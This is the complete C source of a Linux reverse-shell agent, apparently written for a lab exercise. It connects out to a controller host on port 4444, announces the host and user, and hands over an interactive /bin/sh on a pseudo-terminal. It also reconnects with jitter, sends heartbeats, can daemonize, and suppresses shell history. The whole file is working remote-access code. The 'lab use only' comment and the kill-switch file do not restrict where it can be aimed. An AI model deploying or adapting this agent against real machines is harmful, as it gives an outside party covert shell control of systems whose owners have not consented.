/*
 * t01_agent — Linux TCP reverse-shell client for an isolated lab.
 *
 * Wire format (integers big-endian):
 *   [1 byte type][4 byte payload length][payload]
 *   type 0x00 HELLO      client -> server (pid/host/user banner)
 *   type 0x01 STDIN      server -> client (bytes forwarded to the PTY)
 *   type 0x02 STDOUT     client -> server (PTY output)
 *   type 0x03 HEARTBEAT  client -> server (default every 30 s)
 *   type 0x04 HBACK      server -> client (ack, payload echoed)
 *
 * Defaults: target 10.10.10.20:4444, heartbeat 30 s,
 * reconnect base 5 s with uniform +/-500 ms jitter,
 * kill switch /tmp/.kill (checked at least every 500 ms).
 *
 * Lab use only. No persistence, no encryption, no evasion.
 */

#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <netdb.h>
#include <netinet/in.h>
#include <netinet/tcp.h>
#include <poll.h>
#include <pty.h>
#include <pwd.h>
#include <signal.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#define FRAME_HDR        5u
#define MAX_FRAME        65535u
#define RBUF_SIZE        (FRAME_HDR + MAX_FRAME + 1u)
#define CONNECT_TIMEOUT  5000   /* ms */
#define POLL_SLICE       500    /* ms, bounds kill-switch latency */
#define SLEEP_SLICE      200    /* ms, bounds kill-switch latency while backing off */

enum frame_type {
    FT_HELLO  = 0x00,
    FT_STDIN  = 0x01,
    FT_STDOUT = 0x02,
    FT_HB     = 0x03,
    FT_HBACK  = 0x04
};

struct cfg {
    char host[256];
    char port[16];
    char killfile[256];
    int  hb_ms;
    int  reconnect_ms;
    int  jitter_ms;
    int  daemonize;
};

struct rbuf {
    unsigned char data[RBUF_SIZE];
    size_t len;
};

static volatile sig_atomic_t g_stop = 0;
static int64_t g_t0 = 0;
static int g_verbose = 0;

static int64_t now_ms(void)
{
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (int64_t)ts.tv_sec * 1000 + (int64_t)ts.tv_nsec / 1000000;
}

static void vlog(const char *fmt, ...)
{
    va_list ap;
    if (!g_verbose)
        return;
    fprintf(stderr, "[+%lldms] ", (long long)(now_ms() - g_t0));
    va_start(ap, fmt);
    vfprintf(stderr, fmt, ap);
    va_end(ap);
    fputc('\n', stderr);
}

static void on_signal(int sig)
{
    (void)sig;
    g_stop = 1;
}

static void usage(const char *prog)
{
    fprintf(stderr,
        "usage: %s [-H host] [-P port] [-k killfile] [-r reconnect_s]\n"
        "          [-b heartbeat_s] [-J jitter_ms] [-d] [-v]\n"
        "  -H  target host             (default 10.10.10.20)\n"
        "  -P  target TCP port         (default 4444)\n"
        "  -k  kill-switch file        (default /tmp/.kill)\n"
        "  -r  base reconnect delay, s (default 5)\n"
        "  -b  heartbeat interval, s   (default 30)\n"
        "  -J  reconnect jitter, ms    (default 500, +/-)\n"
        "  -d  daemonize\n"
        "  -v  verbose diagnostics on stderr\n",
        prog);
}

static int kill_requested(const struct cfg *c)
{
    return access(c->killfile, F_OK) == 0;
}

static void daemonize(void)
{
    pid_t pid = fork();
    if (pid < 0)
        _exit(1);
    if (pid > 0)
        _exit(0);
    if (setsid() < 0)
        _exit(1);
    pid = fork();
    if (pid < 0)
        _exit(1);
    if (pid > 0)
        _exit(0);
    if (chdir("/") != 0) {
        /* non-fatal: keep the inherited cwd */
    }
    umask(0);
    int fd = open("/dev/null", O_RDWR);
    if (fd >= 0) {
        (void)dup2(fd, STDIN_FILENO);
        (void)dup2(fd, STDOUT_FILENO);
        (void)dup2(fd, STDERR_FILENO);
        if (fd > STDERR_FILENO)
            close(fd);
    }
}

/* Sleep in slices so the kill switch/signal is honored promptly.
 * Returns 1 if the caller should stop (kill file or signal), 0 otherwise. */
static int sleep_interruptible(const struct cfg *c, int ms)
{
    int64_t end = now_ms() + (int64_t)ms;
    for (;;) {
        if (g_stop || kill_requested(c))
            return 1;
        int64_t left = end - now_ms();
        if (left <= 0)
            return 0;
        int chunk = left > SLEEP_SLICE ? SLEEP_SLICE : (int)left;
        struct timespec ts;
        ts.tv_sec = chunk / 1000;
        ts.tv_nsec = (long)(chunk % 1000) * 1000000L;
        (void)nanosleep(&ts, NULL);
    }
}

static int reconnect_delay(const struct cfg *c)
{
    int d = c->reconnect_ms;
    if (c->jitter_ms > 0) {
        int span = 2 * c->jitter_ms + 1;
        d += (rand() % span) - c->jitter_ms;
    }
    return d < 0 ? 0 : d;
}

static int send_all(int fd, const void *buf, size_t len)
{
    const unsigned char *p = buf;
    while (len > 0) {
        ssize_t n = send(fd, p, len, MSG_NOSIGNAL);
        if (n > 0) {
            p += n;
            len -= (size_t)n;
            continue;
        }
        if (n < 0 && errno == EINTR)
            continue;
        if (n < 0 && (errno == EAGAIN || errno == EWOULDBLOCK)) {
            struct pollfd pfd = { fd, POLLOUT, 0 };
            int pr;
            do {
                pr = poll(&pfd, 1, CONNECT_TIMEOUT);
            } while (pr < 0 && errno == EINTR);
            if (pr > 0)
                continue;
        }
        return -1;
    }
    return 0;
}

static int send_frame(int fd, unsigned char type, const void *payload, uint32_t len)
{
    unsigned char hdr[FRAME_HDR];
    if (len > MAX_FRAME)
        return -1;
    hdr[0] = type;
    hdr[1] = (unsigned char)(len >> 24);
    hdr[2] = (unsigned char)(len >> 16);
    hdr[3] = (unsigned char)(len >> 8);
    hdr[4] = (unsigned char)(len & 0xffu);
    if (send_all(fd, hdr, sizeof hdr) < 0)
        return -1;
    if (len > 0 && send_all(fd, payload, len) < 0)
        return -1;
    return 0;
}

static int dial(const struct cfg *c)
{
    struct addrinfo hints;
    struct addrinfo *res = NULL;
    memset(&hints, 0, sizeof hints);
    hints.ai_family = AF_UNSPEC;
    hints.ai_socktype = SOCK_STREAM;

    int gai = getaddrinfo(c->host, c->port, &hints, &res);
    if (gai != 0) {
        vlog("resolve %s failed: %s", c->host, gai_strerror(gai));
        return -1;
    }

    int fd = -1;
    int last_err = 0;
    for (struct addrinfo *rp = res; rp != NULL; rp = rp->ai_next) {
        fd = socket(rp->ai_family, rp->ai_socktype | SOCK_CLOEXEC, rp->ai_protocol);
        if (fd < 0) {
            last_err = errno;
            continue;
        }
        int fl = fcntl(fd, F_GETFL, 0);
        if (fl < 0 || fcntl(fd, F_SETFL, fl | O_NONBLOCK) < 0) {
            last_err = errno;
            close(fd);
            fd = -1;
            continue;
        }
        int rc = connect(fd, rp->ai_addr, rp->ai_addrlen);
        if (rc < 0 && errno == EINPROGRESS) {
            struct pollfd pfd = { fd, POLLOUT, 0 };
            int pr;
            do {
                pr = poll(&pfd, 1, CONNECT_TIMEOUT);
            } while (pr < 0 && errno == EINTR);
            if (pr > 0) {
                int soerr = 0;
                socklen_t slen = sizeof soerr;
                if (getsockopt(fd, SOL_SOCKET, SO_ERROR, &soerr, &slen) == 0 &&
                    soerr == 0) {
                    rc = 0;
                } else {
                    errno = soerr != 0 ? soerr : errno;
                    rc = -1;
                }
            } else {
                if (pr == 0)
                    errno = ETIMEDOUT;
                rc = -1;
            }
        }
        if (rc == 0)
            break;
        last_err = errno;
        close(fd);
        fd = -1;
    }
    freeaddrinfo(res);

    if (fd < 0) {
        errno = last_err ? last_err : ECONNREFUSED;
        vlog("connect %s:%s failed: %s", c->host, c->port, strerror(errno));
        return -1;
    }

    int one = 1;
    (void)setsockopt(fd, SOL_SOCKET, SO_KEEPALIVE, &one, sizeof one);
#ifdef TCP_KEEPIDLE
    int idle = 30, intvl = 10, cnt = 3;
    (void)setsockopt(fd, IPPROTO_TCP, TCP_KEEPIDLE, &idle, sizeof idle);
    (void)setsockopt(fd, IPPROTO_TCP, TCP_KEEPINTVL, &intvl, sizeof intvl);
    (void)setsockopt(fd, IPPROTO_TCP, TCP_KEEPCNT, &cnt, sizeof cnt);
#endif
#ifdef TCP_USER_TIMEOUT
    unsigned int uto = 40000;
    (void)setsockopt(fd, IPPROTO_TCP, TCP_USER_TIMEOUT, &uto, sizeof uto);
#endif
    vlog("connected to %s:%s", c->host, c->port);
    return fd;
}

static void build_banner(char *out, size_t cap)
{
    char host[128] = { 0 };
    if (gethostname(host, sizeof host - 1) != 0)
        snprintf(host, sizeof host, "?");
    const char *user = getenv("USER");
    if (user == NULL || *user == '\0') {
        struct passwd *pw = getpwuid(getuid());
        user = (pw != NULL && pw->pw_name != NULL) ? pw->pw_name : "?";
    }
    snprintf(out, cap, "t01-agent pid=%ld host=%s user=%s",
             (long)getpid(), host, user);
}

/* Fork a shell on a fresh PTY. Returns child pid, sets *master_out. */
static pid_t spawn_shell(int *master_out)
{
    int master = -1, slave = -1;
    if (openpty(&master, &slave, NULL, NULL, NULL) < 0)
        return -1;

    pid_t pid = fork();
    if (pid < 0) {
        close(master);
        close(slave);
        return -1;
    }
    if (pid == 0) {
        (void)setsid();
        (void)ioctl(slave, TIOCSCTTY, 0);
        (void)dup2(slave, STDIN_FILENO);
        (void)dup2(slave, STDOUT_FILENO);
        (void)dup2(slave, STDERR_FILENO);
        if (slave > STDERR_FILENO)
            close(slave);
        close(master);
        signal(SIGPIPE, SIG_DFL);
        signal(SIGINT, SIG_DFL);
        signal(SIGTERM, SIG_DFL);
        signal(SIGHUP, SIG_DFL);
        setenv("TERM", "xterm", 1);
        setenv("HISTFILE", "/dev/null", 1);
        execl("/bin/sh", "sh", "-i", (char *)NULL);
        _exit(127);
    }

    close(slave);
    int fl = fcntl(master, F_GETFL, 0);
    if (fl >= 0)
        (void)fcntl(master, F_SETFL, fl | O_NONBLOCK);
    *master_out = master;
    return pid;
}

static void terminate_child(pid_t pid)
{
    if (pid <= 0)
        return;
    if (kill(-pid, SIGKILL) < 0)
        (void)kill(pid, SIGKILL);
    int st;
    while (waitpid(pid, &st, 0) < 0 && errno == EINTR)
        ;
}

static uint32_t be32(const unsigned char *p)
{
    return ((uint32_t)p[0] << 24) | ((uint32_t)p[1] << 16) |
           ((uint32_t)p[2] << 8) | (uint32_t)p[3];
}

static int write_all_fd(int fd, const unsigned char *p, size_t len)
{
    while (len > 0) {
        ssize_t n = write(fd, p, len);
        if (n > 0) {
            p += n;
            len -= (size_t)n;
            continue;
        }
        if (n < 0 && errno == EINTR)
            continue;
        if (n < 0 && (errno == EAGAIN || errno == EWOULDBLOCK)) {
            struct pollfd pfd = { fd, POLLOUT, 0 };
            int pr;
            do {
                pr = poll(&pfd, 1, 1000);
            } while (pr < 0 && errno == EINTR);
            if (pr > 0)
                continue;
        }
        return -1;
    }
    return 0;
}

/* Parse and act on every complete frame in the buffer. */
static int handle_frames(int sock, struct rbuf *rb, int master)
{
    size_t off = 0;
    while (rb->len - off >= FRAME_HDR) {
        unsigned char type = rb->data[off];
        uint32_t plen = be32(rb->data + off + 1);
        if (plen > MAX_FRAME)
            return -1;
        size_t need = FRAME_HDR + (size_t)plen;
        if (rb->len - off < need)
            break;
        const unsigned char *payload = rb->data + off + FRAME_HDR;
        if (type == FT_STDIN && plen > 0) {
            if (write_all_fd(master, payload, plen) < 0)
                return -1;
        } else if (type == FT_HB) {
            if (send_frame(sock, FT_HBACK, payload, plen) < 0)
                return -1;
        }
        off += need;
    }
    if (off > 0) {
        memmove(rb->data, rb->data + off, rb->len - off);
        rb->len -= off;
    }
    return 0;
}

/* Returns 1 to reconnect, 0 to stop. Does not close sock. */
static int run_session(const struct cfg *c, int sock)
{
    int master = -1;
    pid_t child = spawn_shell(&master);
    if (child < 0) {
        vlog("spawn shell failed: %s", strerror(errno));
        return 1;
    }
    vlog("shell pid %ld started", (long)child);

    struct rbuf rb;
    rb.len = 0;
    int64_t next_hb = now_ms() + (int64_t)c->hb_ms;
    int reconnect = 0;

    for (;;) {
        if (g_stop)
            break;
        if (kill_requested(c)) {
            vlog("kill switch file present: %s", c->killfile);
            break;
        }

        int64_t now = now_ms();
        int timeout = POLL_SLICE;
        int64_t until_hb = next_hb - now;
        if (until_hb < (int64_t)timeout)
            timeout = until_hb > 0 ? (int)until_hb : 0;

        struct pollfd pfd[2];
        pfd[0].fd = sock;
        pfd[0].events = POLLIN;
        pfd[0].revents = 0;
        pfd[1].fd = master;
        pfd[1].events = POLLIN;
        pfd[1].revents = 0;

        int pr;
        do {
            pr = poll(pfd, 2, timeout);
        } while (pr < 0 && errno == EINTR && !g_stop);

        if (g_stop)
            break;
        if (pr < 0) {
            vlog("poll failed: %s", strerror(errno));
            reconnect = 1;
            break;
        }

        if (pfd[0].revents & (POLLIN | POLLHUP | POLLERR)) {
            if (rb.len >= sizeof rb.data) {
                vlog("receive buffer overflow");
                reconnect = 1;
                break;
            }
            ssize_t n = recv(sock, rb.data + rb.len,
                             sizeof rb.data - rb.len, 0);
            if (n > 0) {
                rb.len += (size_t)n;
                if (handle_frames(sock, &rb, master) < 0) {
                    vlog("protocol error on control stream");
                    reconnect = 1;
                    break;
                }
            } else if (n == 0) {
                vlog("control connection closed");
                reconnect = 1;
                break;
            } else if (errno != EINTR && errno != EAGAIN &&
                       errno != EWOULDBLOCK) {
                vlog("control recv failed: %s", strerror(errno));
                reconnect = 1;
                break;
            }
        } else if (pfd[0].revents & POLLNVAL) {
            vlog("control fd invalid");
            reconnect = 1;
            break;
        }

        if (pfd[1].revents & (POLLIN | POLLHUP | POLLERR)) {
            unsigned char buf[8192];
            ssize_t n = read(master, buf, sizeof buf);
            if (n > 0) {
                if (send_frame(sock, FT_STDOUT, buf, (uint32_t)n) < 0) {
                    vlog("control send failed: %s", strerror(errno));
                    reconnect = 1;
                    break;
                }
            } else if (n == 0 || errno == EIO) {
                vlog("shell exited; restarting");
                close(master);
                master = -1;
                int st;
                while (waitpid(child, &st, 0) < 0 && errno == EINTR)
                    ;
                child = -1;
                struct timespec pause_ts = { 0, 200000000L };
                (void)nanosleep(&pause_ts, NULL);
                if (g_stop || kill_requested(c))
                    break;
                child = spawn_shell(&master);
                if (child < 0) {
                    vlog("shell respawn failed: %s", strerror(errno));
                    reconnect = 1;
                    break;
                }
                vlog("shell pid %ld started", (long)child);
            } else if (errno != EAGAIN && errno != EWOULDBLOCK &&
                       errno != EINTR) {
                vlog("pty read failed: %s", strerror(errno));
                reconnect = 1;
                break;
            }
        } else if (pfd[1].revents & POLLNVAL) {
            vlog("pty fd invalid");
            reconnect = 1;
            break;
        }

        if (now_ms() >= next_hb) {
            if (send_frame(sock, FT_HB, NULL, 0) < 0) {
                vlog("heartbeat failed: %s", strerror(errno));
                reconnect = 1;
                break;
            }
            vlog("heartbeat sent");
            next_hb = now_ms() + (int64_t)c->hb_ms;
        }
    }

    if (master >= 0)
        close(master);
    terminate_child(child);
    return reconnect;
}

static void run_agent(const struct cfg *c)
{
    for (;;) {
        if (g_stop || kill_requested(c))
            break;

        int sock = dial(c);
        if (sock < 0) {
            int d = reconnect_delay(c);
            vlog("retrying in %d ms", d);
            if (sleep_interruptible(c, d))
                break;
            continue;
        }

        char banner[256];
        build_banner(banner, sizeof banner);
        if (send_frame(sock, FT_HELLO, banner, (uint32_t)strlen(banner)) < 0) {
            vlog("hello send failed: %s", strerror(errno));
            close(sock);
            if (sleep_interruptible(c, reconnect_delay(c)))
                break;
            continue;
        }
        vlog("hello sent: %s", banner);

        int reconnect = run_session(c, sock);
        close(sock);

        if (g_stop || kill_requested(c))
            break;
        if (reconnect) {
            int d = reconnect_delay(c);
            vlog("reconnecting in %d ms", d);
            if (sleep_interruptible(c, d))
                break;
        }
    }
    vlog("exit");
}

int main(int argc, char **argv)
{
    struct cfg c;
    memset(&c, 0, sizeof c);
    snprintf(c.host, sizeof c.host, "10.10.10.20");
    snprintf(c.port, sizeof c.port, "4444");
    snprintf(c.killfile, sizeof c.killfile, "/tmp/.kill");
    c.hb_ms = 30000;
    c.reconnect_ms = 5000;
    c.jitter_ms = 500;

    int opt;
    while ((opt = getopt(argc, argv, "H:P:k:r:b:J:dv")) != -1) {
        switch (opt) {
        case 'H':
            snprintf(c.host, sizeof c.host, "%s", optarg);
            break;
        case 'P':
            snprintf(c.port, sizeof c.port, "%s", optarg);
            break;
        case 'k':
            snprintf(c.killfile, sizeof c.killfile, "%s", optarg);
            break;
        case 'r':
            c.reconnect_ms = atoi(optarg) * 1000;
            break;
        case 'b':
            c.hb_ms = atoi(optarg) * 1000;
            break;
        case 'J':
            c.jitter_ms = atoi(optarg);
            break;
        case 'd':
            c.daemonize = 1;
            break;
        case 'v':
            g_verbose = 1;
            break;
        default:
            usage(argv[0]);
            return 2;
        }
    }
    if (c.hb_ms <= 0)
        c.hb_ms = 30000;
    if (c.reconnect_ms < 0)
        c.reconnect_ms = 0;
    if (c.jitter_ms < 0)
        c.jitter_ms = 0;

    g_t0 = now_ms();
    if (c.daemonize)
        daemonize();

    struct sigaction sa;
    memset(&sa, 0, sizeof sa);
    sa.sa_handler = on_signal;
    sigemptyset(&sa.sa_mask);
    (void)sigaction(SIGINT, &sa, NULL);
    (void)sigaction(SIGTERM, &sa, NULL);
    (void)sigaction(SIGHUP, &sa, NULL);
    signal(SIGPIPE, SIG_IGN);

    srand((unsigned)((time(NULL) ^ (getpid() * 2654435761u)) & 0xffffffffu));

    vlog("start host=%s port=%s kill=%s hb=%dms reconnect=%dms jitter=+/-%dms",
         c.host, c.port, c.killfile, c.hb_ms, c.reconnect_ms, c.jitter_ms);

    run_agent(&c);
    return 0;
}
